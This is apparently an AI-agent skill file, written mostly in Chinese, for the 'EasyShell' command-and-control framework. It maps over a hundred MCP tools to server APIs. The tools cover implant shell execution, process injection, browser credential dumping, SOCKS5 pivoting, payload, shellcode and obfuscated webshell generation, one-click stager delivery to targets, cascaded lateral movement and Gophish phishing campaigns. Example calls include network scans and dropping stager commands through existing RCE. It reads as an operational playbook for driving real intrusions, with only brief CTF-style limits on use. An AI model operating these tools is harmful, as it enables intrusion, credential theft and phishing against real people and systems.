---
name: easyshell-mcp
description: >-
  EasyShell MCP 工具全集与 server/web API 映射：诊断、文件、隧道、后渗透、插件、
  载荷生成、邮件钓鱼。用户补充 MCP 功能、查 API 对应关系、或开发 easyshell 时使用。
---

# EasyShell MCP 工具参考（easyshell-mcp）

> **使用边界（先读）**：EasyShell / WebShell MCP 是**后渗透 C2 管理通道**，不是 ssh / nc / telnet / curl / 浏览器 / 端口扫描器，也不是“测试目标能否连上”的连接器。
> 只有已取得真实控制权（命令执行 / 主机权限 / 应用或数据库权限，或已连接成功的真实 WebShell）且确需后渗透时才调用；开局侦察、Web/API 请求、PWN 远端交互、常规连接先用原生工具（http_send / curl / exec / pwntools 等）。
> 会话类工具必须使用 `easyshell_list_clients` 返回的真实在线 UID / `webshell_connect` 返回的 `session_id`；不编造 UID、不反复上线/建监听；经典单点题拿到 Flag 或判题成功即停止后渗透动作。

完整安装见 `easyshell-package/README.md`（支持 Cursor / Claude Code / Codex）。

## 工具名

| 平台 | 工具名形态 |
|------|-----------|
| Cursor / Claude Code / Codex | `easyshell_exec_cmd`（WebShell 为 `webshell_exec`，同一个 server） |

装好后 `/mcp` 里应能看到全部 112 个工具；`easyshell_config.py --reinstall` 一次写好三家的配置。

## 架构

```
MCP (server.py)
  → easyshell_api.py（AES-GCM + RSA，与 easyshell_web 一致）
  → easyshell_server /prod-api/api
  → 植入体
```

| 组件 | 说明 |
|------|------|
| MCP 服务 | `easyshell-package/easyshell-mcp/server.py` |
| API 客户端 | `easyshell-package/easyshell-mcp/easyshell_api.py` |
| 一键配置 | `easyshell-package/easyshell-mcp/easyshell_config.py` |

## 功能覆盖矩阵（Skills vs 现有能力）

> 对照 Web 顶栏模块与 TeamServer API。

| 功能模块 | Web 入口 | Skills | MCP |
|----------|----------|--------|-----|
| 仪表盘 | /home | ✅ | diagnose / server_info |
| 客户端列表 | /Clients | ✅ easyshell-real | list_clients / get_client |
| 客户端分组 / 拓扑 | /Clients | ✅ easyshell-payload | list/set_client_groups |
| 批量命令 | /Clients 分组菜单 | ✅ easyshell-payload | batch_exec |
| 交互终端 | /client/shell | ✅ easyshell-real | exec_cmd（轮询） |
| 交互 WS 终端 | 同上（WebSocket） | △ easyshell-payload | — |
| 文件管理 | /client/files | ✅ | list/read/upload/delete |
| 文件 mkdir/rename/stage | 文件页 | — | — |
| 下载管理 | /Auxiliary | ✅ | request/list/pull_download |
| 进程 / 注入 / 迁移 | /client/pid | ✅ | list/kill/inject/migrate |
| 屏幕截屏 / 归档历史 | /client/screen | ✅ easyshell-real | capture / history / history_get / history_delete |
| 屏幕键鼠实时 / 录屏 | /client/screen（WS 流） | △ easyshell-payload | —（仅 Web） |
| HVNC | 客户端菜单 | △ easyshell-payload | — |
| 网络代理 SOCKS5 | /Tunnel | ✅ | start/stop/list/test/probe/reconcile/curl |
| 正向转发 forward | /Tunnel | ✅ | start_tcp_tunnel（Type=forward，兼容 tcp/stcp/http） |
| 反向映射 backward | /Tunnel | ✅ | socks5/start（Type=backward，原 rport） |
| 多级 HOP 路由 | /Tunnel、拓扑 | ✅ | GET socks5/route；ParentUid → HOP 链 |
| 拓扑 ParentUid | /Clients 拓扑 | ✅ easyshell-real | set/get_topology_parent |
| 信息扫描 / 浏览器密码 | /client/auxiliary | ✅ | search/dump_browser |
| 脚本菜单 CNA | /client/script-plugins | ✅ | list_script_plugins |
| 监听器 | /Listeners | ✅ | list/add/control |
| 一键上线命令（含 15 分钟窗口） | /Listeners →「一键上线」 | ✅ easyshell-c2 | oneclick_command / listener_stage_unlock |
| Web 投递 | /Listeners → Web 投递 | ✅ easyshell-payload | start/list/webdelivery_control（默认自动 temp-unlock） |
| 客户端生成 GenServer | /Server | ✅ easyshell-payload | gen_payload |
| Shellcode stageless | /Server | ✅ easyshell-payload | gen_shellcode |
| Shellcode stage 分阶段 | /Server、监听器 | △ easyshell-payload | — |
| 插件运行 | /Plugins | ✅ | memory_exec / execute_plugin |
| 凭据列表 | 脚本插件面板 | ✅ | list_credentials |
| 邮件钓鱼 Gophish | /Gophish | ✅ easyshell-phishing | gophish_*（14 个：CRUD/结果/导入/附件） |
| 系统设置 / 审计 / 数据库 | /System | △ easyshell-payload | — |
| 本机 HTTP 探测 | — | ✅ lateral | send_http |

**结论：** 实战主链路 + 载荷投递 + 钓鱼 + 分组批量 + **单次截屏/归档历史** **已覆盖**；
实时键鼠 / HVNC / WS 终端、Stage 分阶段 shellcode、系统运维类仍 **仅 Web**。

---

## MCP 工具 → Server API → Web 功能

### 基础 / 诊断

| MCP 工具 | API | Web 页面 |
|----------|-----|----------|
| `easyshell_diagnose` | server-runtime + clientslist + socks5/list | 仪表盘 |
| `easyshell_server_info` | client/server-runtime | /home |
| `easyshell_list_clients` | client/clientslist | /Clients |
| `easyshell_set_sleep` | client/sleep | 客户端右键菜单 |
| `easyshell_clear_shell` | client/shell/clearshellcontent | 交互终端 |

### Shell 命令

| MCP 工具 | API | Web |
|----------|-----|-----|
| `easyshell_exec_cmd` | sendcommand + getshellcontent | ClientShell |

### 文件

| MCP 工具 | API | Web |
|----------|-----|-----|
| `easyshell_list_drives` | client/file/drives | /client/files |
| `easyshell_list_dir` | client/file/tree | /client/files |
| `easyshell_read_file` | client/file/filecontent | /client/files |
| `easyshell_upload_file` | client/file/upload (multipart) | /client/files |
| `easyshell_delete_file` | client/file/delete | /client/files |

### 进程

| MCP 工具 | API | Web |
|----------|-----|-----|
| `easyshell_list_processes` | client/pid | /client/pid |

### 隧道

| MCP 工具 | API | Web |
|----------|-----|-----|
| `easyshell_start_socks5` | socks5/start（`GroupKey` 可选，同端口多 implant 轮询） | /Tunnel, /client/socks5 |
| `easyshell_stop_socks5` | socks5/close + delete | 同上 |
| `easyshell_list_tunnels` | socks5/list（含 Phase / GroupKey） | 同上 |
| `easyshell_tunnel_test` | socks5/test（快速：端口+植入体在线） | 同上 |
| `easyshell_tunnel_probe` | socks5/probe（深度：SOCKS5 CONNECT / TCP 链路） | 隧道页「端到端」 |
| `easyshell_tunnel_reconcile` | socks5/reconcile（校正异常监听） | 隧道页「校正异常」 |
| `easyshell_tunnel_curl` | 本机 curl --socks5 | — |

### 插件 / 内存执行

| MCP 工具 | API | Web |
|----------|-----|-----|
| `easyshell_memory_exec` | plugin/memory-exec | ClientShell, /Plugins |
| `easyshell_list_plugins` | plugin/memory-exec-candidates | 内存执行下拉 |
| `easyshell_list_script_plugins` | client/script-plugins/manifest | /client/script-plugins |
| `easyshell_list_listeners` | listener/list | /Listeners |

### 后渗透

| MCP 工具 | API | Web |
|----------|-----|-----|
| `easyshell_search_sensitive` | client/searchsensitive | /client/auxiliary |
| `easyshell_list_sensitive` | sensitive/list/:uid | 同上 |
| `easyshell_read_sensitive` | sensitive/content/:id | 同上 |
| `easyshell_dump_browser` | client/dumpbrowser | postexHelper |
| `easyshell_list_dump_browser` | dumpbrowser/list/:uid | 同上 |
| `easyshell_list_credentials` | credentials/list | 脚本插件凭据面板 |

### 屏幕截屏（对话展示）

> 单次截屏是同步 REST（`GET client/screen/capture`，同步等植入体回包）；
> 实时键鼠/录屏是 WebSocket 流（ws/screen），MCP 不支持。
> 图片默认落 **MCP 工作目录 easyshell_screenshots/**（env `EASYSHELL_SCREENSHOT_DIR` 可改），
> 工具返回本地路径后，用图像读取/查看能力打开即可在对话中展示并分析。

| MCP 工具 | API | Web |
|----------|-----|-----|
| `easyshell_screen_capture` | GET client/screen/capture → 落盘 + POST screen/history（归档） | /client/screen 单次截屏 |
| `easyshell_screen_history` | GET client/screen/history | 截屏历史抽屉 |
| `easyshell_screen_history_get` | GET client/screen/history/file（明文 query 下载） | 历史下载 |
| `easyshell_screen_history_delete` | DELETE client/screen/history | 历史删除 |

### 本机 HTTP（不经植入体）

| MCP 工具 | 说明 |
|----------|------|
| `easyshell_send_http` | MCP 主机直连 HTTP，用于 Nacos/禅道等 |

### 植入体详情 / 进程 / 备注

| MCP 工具 | API | Web |
|----------|-----|-----|
| `easyshell_get_client` | client/clientslist | /Clients |
| `easyshell_get_note` / `save_note` | client/note/* | /client/notes |
| `easyshell_kill_process` | client/pid/kill | /client/pid |
| `easyshell_inject_process` | client/pid/inject | /client/pid |
| `easyshell_migrate_process` | client/pid/migrate | /client/pid |

### 文件下载链

| MCP 工具 | API | Web |
|----------|-----|-----|
| `easyshell_request_download` | client/file/download | /client/downloads |
| `easyshell_list_downloads` | client/downloads/info | 同上 |
| `easyshell_pull_download` | client/downloads/downloaded_file | 同上 |
| `easyshell_upload_status` | client/uploads/info | /client/files |

### 载荷生成 / Web 投递 / 钓鱼 Hub

| MCP 工具 | API | Web |
|----------|-----|-----|
| `easyshell_gen_payload` | client/GenServer（`outboundProxy` = 级联桥地址） | /Server |
| `easyshell_gen_shellcode` | shellcode/stageless | /Server |
| `easyshell_start_webdelivery` | webdelivery/start（可带 `outboundProxy` / `download_host`） | /Listeners → Web 投递 |
| `easyshell_webdelivery_control` | webdelivery/close\|delete\|open\|temp-* | 同上 |
| `easyshell_gophish_status` | gophish-hub/status | /Gophish |
| `easyshell_gophish_build_attachment` | gophish-hub/build-attachment | 模板 → 载荷附件 |
| `easyshell_gophish_{list,create,update,delete,batch_delete}` | gophish/api/{resource}(/batch_delete) | /Gophish 各 Tab |
| `easyshell_gophish_dashboard` | gophish/api/campaigns/summary | /Gophish 首页 |
| `easyshell_gophish_campaign_results` | gophish/api/campaigns/{id}/results | 活动结果页 |
| `easyshell_gophish_campaign_control` | …/complete、…/results/retry_failed | 结果页操作 |
| `easyshell_gophish_send_test_email` | gophish/api/util/send_test_email | SMTP → 测试 |
| `easyshell_gophish_import_{group,site,email}` | gophish/api/import/* | 组/落地页/模板导入 |

### 客户端分组 / 批量

| MCP 工具 | API | Web |
|----------|-----|-----|
| `easyshell_list_client_groups` | client/groups | /Clients 拓扑 |
| `easyshell_set_client_group` | client/group | 同上 |
| `easyshell_batch_exec` | sendcommand × N | 分组 → 批量命令 |

### 监听器 / 一键上线 / 正向连接 / Web 投递

| MCP 工具 | API | Web |
|----------|-----|-----|
| `easyshell_add_listener` | listener/add | /Listeners |
| `easyshell_listener_control` | listener/open\|close\|delete | 同上 |
| `easyshell_oneclick_command` | listener/list + settings/list + listener/stage-temp-unlock | /Listeners →「一键上线」 |
| `easyshell_listener_stage_unlock` | listener/stage-temp-unlock（默认 900s，上限 3600s） | 同上（开窗） |
| `easyshell_forward_connect` | forward-connection | /Tunnel |
| `easyshell_list_webdelivery` | webdelivery/list | /Listeners |
| `easyshell_start_webdelivery` | webdelivery/start（默认顺带 temp-unlock） | /Listeners |
| `easyshell_webdelivery_control` | webdelivery/close\|delete\|open\|temp-unlock\|temp-revoke | 同上 |
| `easyshell_start_tcp_tunnel` | socks5/start (Type=forward，兼容 tcp) | /Tunnel |
| `easyshell_start_stcp_tunnel` | socks5/start (Type=forward + Sk) | /Tunnel |
| `easyshell_start_http_tunnel` | socks5/start (Type=forward/http) | /Tunnel |

### 级联（内网横向投递）

| MCP 工具 | 服务端 API | 用途 |
|----------|-----------|------|
| `easyshell_cascade_plan` | client/clientslist + listener/list + client/relay-address(preview) | **只读预检**：父机/网卡/监听器/桥预览 + 禁止事项 |
| `easyshell_cascade_options` | client/cascade/options | **可选项**：中继网卡、子机可达上级 IP、端口候选（含占用）、可用监听器 |
| `easyshell_cascade_deliver` | client/cascade/deliver（新服务端优先；旧服务端回退本地编排） | **级联投递一条龙**：建桥 → 开窗 → 父机反向隧道 → 返回子机可执行命令 |
| `easyshell_cascade_bridge` | client/relay-address | 只建桥（deliver 内部会用，一般不用手调） |
| `easyshell_cascade_verify` | socks5/start + tunnel probe | 级联链路端到端自检 |
| `easyshell_set_relay_ip` | client/topology/relayip | 多网卡指定桥/中继网段 |
| `easyshell_get_tunnel_route` | client/tunnel/route | 看多级 HOP 路由链 |

分阶段端点新增 `?proxy=<桥地址>`：`GET /file/<arch>?proxy=tcp://<跳板机>:<桥端口>` 会现场生成
**带 outboundProxy 的植入体**（受一键上线同一道窗口约束）。`cascade_deliver` 就是用它把载荷
经父机反向隧道送到子机，不需要 Web 投递、也不需要在父机落文件。
| `easyshell_get_tunnel_route` | GET socks5/route | 多级路由查询 |
| `easyshell_set_topology_parent` | POST client/topology/parent | 拓扑 ParentUid |
| `easyshell_start_backward_tunnel` | socks5/start (Type=backward) | 反向映射 |
| `easyshell_execute_plugin` | plugin/execute | /Plugins |

> **一键上线窗口期（重要）**：命令是 `GET <connectAddress><basePath><one_click_stage_path>[/win]`，
> 该 GET 只有在「系统设置 `one_click_stage_enabled`（永久）」或「该监听器的临时窗口」内才放行，
> 否则 `http.NotFound` → 目标上 curl/certutil 拿到 **404**。临时窗口默认 **900 秒（15 分钟）**、
> 上限 3600 秒、只存在内存里（服务重启即失效）——所以命令**每次重新获取**，不要复用上一条。
>
> **Web 投递同理**：系统设置 `webdelivery_anonymous_enabled` 关着、且该端口没有临时窗口时，
> `GET /<文件名>` 一律 404；`easyshell_start_webdelivery` 现在默认自动 `temp-unlock` 900 秒。

### 仅 Web / API（暂无 MCP 工具）

| 能力 | API | Web |
|------|-----|-----|
| 客户端退出 | client/exit、client/exit/batch | 客户端右键 |
| 屏幕键鼠实时 / 录屏流 | client/screen/input、keylog、ws/screen | /client/screen |
| HVNC | client/hvnc/*、ws/hvnc | 客户端菜单 |
| 交互 WS Shell | ws/interactive | /client/shell |
| Shellcode stage 分阶段 | shellcode/stage、stage2-url | /Server、监听器 |
| 文件 mkdir/rename | client/file/mkdir、rename | /client/files |
| Linux 执行 | bin/executelinuxscript、executelinuxbin | /Plugins |
| 凭据 dump / pypykatz | credentials/dumps | 后渗透面板 |
| Gophish 活动/模板/SMTP CRUD | /gophish/api/* | /Gophish（MCP：`gophish_*` 14 个工具已覆盖） |
| 系统设置 / 审计 / 数据库 / 用户 | settings/*、audit/*、database/* | /System |

### 邮件钓鱼（Gophish Hub — Web 详细操作）

| 能力 | API | MCP 工具 |
|------|-----|----------|
| 活动 / 模板 / SMTP / 落地页 CRUD | `/gophish/api/*` | `easyshell_gophish_list/create/update/delete/batch_delete` |
| 活动结果 / 凭据 | `campaigns/{id}/results`、`/summary` | `easyshell_gophish_campaign_results`、`dashboard` |
| 归档 / 重投失败 | `campaigns/{id}/complete`、`results/retry_failed` | `easyshell_gophish_campaign_control` |
| 导入用户组 / EML / 克隆站点 | `import/*` | `easyshell_gophish_import_group/email/site` |
| 测试邮件 | `util/send_test_email` | `easyshell_gophish_send_test_email` |

> `gophish/` 前缀跳过 AES 封装（`api_crypto.go` 的 `shouldSkipAPICrypto`），MCP 侧走
> `skip_encrypt=True`，明文 JSON + JWT 即可；路径白名单见 `proxy_security.go`。
> campaign 用 **name** 引用 template/page/smtp/groups。完整 SOP 见 [[easyshell-phishing]]。

## WebShell（内嵌引擎）：生成脚本 = 脚本类型 + 加密器

WebShell 工具族是 `webshell_*`（21 个），走 `/prod-api/api/webshell/rpc`。
**生成/登记脚本前先 `webshell_list_payloads()`**——`payload`（脚本类型）与
`cryption`（加密器/协议）两个字段只能取它列出来的值：

| 脚本类型 payload | 语言 | 落地扩展名 | 支持的加密器 cryption |
|---|---|---|---|
| `PhpDynamicPayload` | PHP | `.php` | `PHP_XOR_BASE64`、`PHP_XOR_RAW`、`PHP_EVAL_XOR_BASE64`、`PHP_AES_XOR_BASE64` |
| `AspDynamicPayload` | ASP (VBScript) | `.asp` | `ASP_XOR_BASE64`、`ASP_BASE64`、`ASP_XOR_RAW`、`ASP_RAW`、`ASP_EVAL_BASE64` |
| `JavaDynamicPayload` | Java (JSP) | `.jsp` / `.jspx` | `JAVA_AES_BASE64`、`JAVA_AES_BASE64Ex`、`JAVA_AES_RAW`、`JAVA_GZIP`、`JAVA_XOR_IMAGE` |
| `CShapDynamicPayload` | C# (.NET) | `.aspx` / `.ashx` / `.asmx` | `CSHAP_AES_BASE64(_Ex)`、`CSHAP_AES_RAW`、`CSHAP_GZIP`、`CSHAP_XOR_IMAGE`、`CSHAP_ASMX_AES_BASE64(_Ex)`、`CSHAP_ASMX_XOR_IMAGE`、`*_ASHX` 四件套、`CSHAP_EVAL_AES_BASE64(_ASHX)` |
| `NodeDynamicPayload` | Node.js | `.js` | `NODE_AES_BASE64`、`NODE_XOR_BASE64`（可省，默认 AES） |

```python
webshell_list_payloads()                       # 总表：类型/语言/扩展名/密钥要求/加密器
webshell_list_payloads("JavaDynamicPayload")   # 详情 + 可直接改用的调用模板
webshell_generate_loader(                      # 生成脚本落本机 webshell_payloads/
    payload="PhpDynamicPayload", cryption="PHP_AES_XOR_BASE64",
    password="PASS", secret_key="SECRET", url="http://target/shell.php",
    encoding="UTF-8",
)
webshell_add_target({...})                     # 登记已落地脚本（必填 url/password/payload/cryption）
webshell_rpc("GetPayloadNames")                # 逃生口：权威清单
```

- **密钥**：除 `PHP_EVAL_XOR_BASE64` 外 `secret_key` 必填；`encoding` 只有 `UTF-8` / `GBK`。
- **Java 三件套**：`jsp_loader_suffix`=`jsp`|`jspx`、`jsp_ws_namespace`=`javax`(Tomcat 9-)|`jakarta`(Tomcat 10+)、
  `jsp_obfuscation`=`off|unicode|decimal|hex|xml|random|double`（后四者仅 jspx）。
- **C# 形态**：`ASMX_*` → `.asmx`（要 SOAP handler）、`*_ASHX` → `.ashx`（generic handler）、其余 → `.aspx`。
- **Node**：产物是完整脚本，节点上 `node shell.js 41888` 起服务，`url` 指该端口；不是 stub+首连注入。
- `loader_profile="compact"`：小体积/WAF 友好，不支持 C2 Profile；`save_on_console=True` 额外在控制台落一份。

**完整使用教程：** [easyshell-package/README.md](../../easyshell-package/README.md)

## MCP 常见坑（Agent 必读）

| 问题 | 原因 | 正确做法 |
|------|------|----------|
| 上传/命令「已下发」但目标无文件 | 旧版 `list_clients` 只展示 UID 前 12 位，误用截断 UID 会导致 `SendCommandBytes: 无可用传输层` | 使用 **完整 32 位 UID**；或调用 `easyshell_get_client`；新版 MCP 支持 UID 前缀自动解析 |
| `upload_status` 全显示 `?` | JSON 字段为 `fileName`/`uploadPart`/`status`，非 PascalCase | 已修复；应看到 `done` / `dispatching` / `error` |
| `upload_file` 立即返回成功 | API 只表示「入队」，植入体接收需轮询 | 新版 MCP 会等到 `status=done` 或报错再返回 |
| `remote_path` 写目录 | 参数名为路径但需 **含文件名** | `C:/Users/Muhan/Desktop/6f7a.jpg`，不是只写 `Desktop/` |
| `list_dir` 误报空目录 | API 返回 `entries` 数组，旧 MCP 只读 `items`/`children` | 已修复；应能列出 Desktop 下文件 |
| `screen_capture` 超时/无回包 | 慢 Beacon（http/dns sleep 大）或植入体离线 | 先 `easyshell_set_sleep(uid, 3)`，`timeout` 拉大到 300；离线会明确报错 |
| `screen_capture` 返回非图像 | Windows 宿主无桌面会话 / GDI 截屏失败 | 看 Shell 中 `!Error`；服务端只收有效 Base64 图像 |
| 目标上 curl/certutil 拉一键脚本 **404** | 一键脚本路径的 GET 只在「永久开关 `one_click_stage_enabled`」或「该监听器临时窗口」内放行（`StageEndpointsAllowed` → `http.NotFound`），窗口默认 **900 秒**且只在内存里 | 重新 `easyshell_oneclick_command(...)`（会重新开窗并换落地名），或在控制台开永久开关；别复用旧命令 |
| Web 投递下载 **404** | 系统设置 `webdelivery_anonymous_enabled` 关着、该端口又没有临时窗口（`gatedWebDeliveryBytesHandler`） | `easyshell_start_webdelivery(...)` 现在默认自动 unlock 900s；过期后 `easyshell_webdelivery_control("temp-unlock", port, 1800)` |
| 一键上线命令想改路径 | 路径来自系统设置 `one_click_stage_path`（默认 `/file`，须单段 `/xxx`） | `easyshell_oneclick_command(stage_path="/update")` 覆盖，或改系统设置 |
| 内网子机命令执行了却**永远不上线** | 命令里的 URL 指向监听器 ConnectAddress（TeamServer），子机只能到跳板机 | 改用 `easyshell_cascade_deliver`（URL 指向跳板机 + `?proxy=<桥地址>`）；别再建 connect=桥地址 的「承接监听器」 |
| `gen_payload` 生成的客户端内网连不上 | 漏了 `outbound_proxy`（= 桥地址），产物是直连载荷 | `easyshell_gen_payload(..., outbound_proxy="tcp://<跳板机>:10800")` |
| `webshell_generate_loader` 报 `secretKey 不能为空` / 加密器不认识 | 密钥除 `PHP_EVAL_XOR_BASE64` 外必填；`cryption` 必须属于该 `payload` | 先 `webshell_list_payloads()` 取合法组合（或 `webshell_rpc("GetCryptionNames", ["<payload>"])`） |
| C# 脚本落地后访问 404/500 | `.asmx` 要 SOAP、`.ashx` 要 generic handler、`.aspx` 要 WebForms，与加密器是一一对应的 | 按加密器后缀选落地形态（`ASMX_*`→asmx、`*_ASHX`→ashx、其余→aspx），并确认站点 handler 已启用 |

**文件上传标准流程：**

```python
easyshell_list_clients()          # 取完整 UID
easyshell_upload_file(
    uid="8467e2e328fda321edd5a5525dda6bcf",
    local_path=r"C:\Users\doki\Desktop\file.jpg",
    remote_path="C:/Users/Muhan/Desktop/file.jpg",
)
easyshell_list_dir(uid, "C:/Users/Muhan/Desktop")  # 验证
```

## 快速场景

```python
# 1. 诊断
easyshell_diagnose()

# 2. 内网信息收集
easyshell_list_processes(uid)
easyshell_search_sensitive(uid, "C:/")
easyshell_list_sensitive(uid)  # 等 30s 后

# 3. fscan 内存执行
easyshell_memory_exec(uid, "easyshell_plugins/tools/fscan.exe", "inline-bin", "-h 10.0.0.0/24 -np -o C:/r.txt")
easyshell_read_file(uid, "C:/r.txt")

# 4. 新目标上线（优先「一键上线」，不要先想着 web 分发）
easyshell_list_listeners()                     # 确认有 open 监听器，记 listenAddress / type://connectAddress
cmd = easyshell_oneclick_command("0.0.0.0:8080", os_name="windows")   # 出命令 + 顺手开 15 分钟窗口
# → 把命令直接丢到目标上执行（走已有 RCE/webshell）
# → 窗口默认 900 秒、只在内存里：没上线就重新 easyshell_oneclick_command 取新命令（别复用旧的）
# → 能开系统设置「监听器一键上线（永久）」就开，省掉反复开窗
easyshell_list_clients(online_only=True)       # 轮询确认上线
# 仅当目标没有命令执行能力、必须自己下载时才用下面这条（默认自动 temp-unlock 900s）：
easyshell_start_webdelivery("websocket://c2:443", "windows", "amd64", "8088")

# 4.1 内网横向：子机连不到 TeamServer（只能到跳板机）→ 级联投递，别用一键上线/Web 投递
easyshell_cascade_plan(parent_uid="<跳板机uid>", child_host="192.168.2.77")   # 只读预检
out = easyshell_cascade_deliver(parent_uid="<跳板机uid>", relay_ip="<父机在子机网段的IP>", os_name="windows")  # 建桥+中继+投递命令
# → 把 out 里的命令丢到子机命令通道执行；随后 list_clients 出现 ParentUid=跳板机 的新会话
easyshell_cascade_verify(uid="<子机uid>", target="127.0.0.1:445")            # 验链路
# 只有需要本地文件时才 gen_payload(..., outbound_proxy="tcp://<跳板机>:10800")

# 5. 隧道 + Nacos
easyshell_start_socks5(uid, port=1080)
# 多植入体负载组（同端口轮询，参考 frp group）
easyshell_start_socks5(uid_a, port=1080, group_key="scan")
easyshell_start_socks5(uid_b, port=1080, group_key="scan")
easyshell_tunnel_test(uid, 1080)          # 快速探测
easyshell_tunnel_probe(uid, 1080, target="8.8.8.8:53")  # SOCKS5 端到端
easyshell_tunnel_curl(1080, "http://192.168.1.10:8848/nacos/")
easyshell_send_http("http://直连目标:8848/nacos/v1/auth/users?pageNo=1&pageSize=10", headers="User-Agent: Nacos-Server")

# 6. 远程截屏 → 对话展示
easyshell_screen_capture(uid)                # 截屏：本机 easyshell_screenshots/xxx.png + 归档 id
easyshell_screen_history(uid)                # 列出该 uid 截屏归档
easyshell_screen_history_get(42)             # 回看/下载归档 id=42 到本机展示
# 展示：用图像查看能力打开返回的本地图片路径即可在对话中看到截图
```

## 关联 Skills

> 安装后为并列 skill（`.cursor/skills/<名>/SKILL.md`）；包内权威源是
> `easyshell-package/skill/<名>.md` 一份。

- `easyshell-c2` — 执棋默认通道（一律用本机 easyshell MCP）
- `easyshell-payload` — 载荷生成与 Web 投递（一键上线优先）
- `easyshell-phishing` — 邮件钓鱼演练 SOP
- `easyshell-real` — C2 实战 SOP
- `easyshell-lateral` — 内网横向
- `easyshell-pentest` — 架构与漏洞链
